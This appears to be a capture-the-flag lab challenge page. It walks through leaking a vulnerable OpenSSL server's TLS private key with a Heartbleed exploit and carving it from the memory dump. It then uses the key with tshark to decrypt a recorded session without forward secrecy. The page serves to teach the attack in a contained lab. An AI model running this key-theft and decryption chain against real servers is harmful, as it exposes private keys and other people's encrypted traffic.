# Level 4 — Decrypt a captured TLS session with the stolen key

**Category:** attack · **Points:** 400 · **Target:** `vulnerable` (OpenSSL 1.0.1f, port 4433)

## Scenario
In level 2 you stole the server's TLS **private key** and shrugged — the portal
re-encrypts its traffic on every connection, so what's one key worth? This is
what it's worth. Someone kept a **packet capture** of a victim's encrypted
session to the server. The session used RSA key exchange — no forward secrecy —
so the very key you leaked is enough to **decrypt the whole conversation after
the fact**. The victim's secret is sitting in that capture in plaintext, waiting
for the key.

## Your objective
Leak the server's private key with Heartbleed (as in level 2), download the
published capture `flag4.pcap`, and **decrypt it with the key** to read the
victim's secret. The flag is inside the decrypted session.

## What you're given
- `vulnerable` — OpenSSL 1.0.1f TLS server on `vulnerable:4433`. Its private key
  is resident in heap memory (leak it with Heartbleed), and at boot it recorded
  one victim session into `flag4.pcap`.
- `webapp` — the portal at <http://localhost:8090>; it serves the capture at
  <http://localhost:8090/flag4.pcap>. The ciphertext is public — only the key
  decrypts it.
- `attacker` — the Heartbleed client (`heartbleedExploit.py`) **and** `tshark`,
  ready to decrypt the capture.

## Steps
> Assumes the lab is already up. If not, see [docs/how-to-run.md](../../docs/how-to-run.md).
```bash
# 1. leak the private key and carve it out (the level-2 skill), reversing the
#    ~ / _ encoding the server used to keep it on one line in memory
docker compose run --rm -T attacker python3 heartbleedExploit.py vulnerable --raw > leak.bin
tr -c '[:print:]' '\n' < leak.bin \
  | grep -oE 'keypem=-----BEGIN_PRIVATE_KEY-----[^ ]*-----END_PRIVATE_KEY-----' | head -1 \
  | sed 's/^keypem=//' | tr '~_' '\n ' > server.key
#    run the exploit again if the key isn't in this dump

# 2. download the captured victim session
curl -s http://localhost:8090/flag4.pcap -o flag4.pcap

# 3. decrypt it with the stolen key and read the victim's request
tshark -r flag4.pcap -o 'uat:rsa_keys:"server.key",""' -d tcp.port==4434,tls \
  -Y http.request -T fields -e http.request.uri
#    -> /account?corp_secret=CTF_FLAG{...}
```

Prefer a GUI? Open `flag4.pcap` in **Wireshark**, go to
*Preferences → Protocols → TLS → RSA keys list*, add `server.key`, then filter on
`http` — the decrypted request appears with the flag in its query string.

## Hints
<details><summary>Hint 1</summary>This level reuses level 2: you need the server's private key first. The new part is using it to decrypt recorded traffic.</details>
<details><summary>Hint 2</summary>The capture decrypts with the key <b>alone</b> because the session used RSA key exchange (cipher <code>TLS_RSA_WITH_AES_128_CBC_SHA</code>) — there is no forward secrecy to stop you.</details>
<details><summary>Hint 3</summary>The victim's secret is in the decrypted HTTP request line, as a query parameter: <code>corp_secret=CTF_FLAG{...}</code>.</details>

## Submitting
```bash
./ctf.sh submit attack-04 'CTF_FLAG{...}'
```
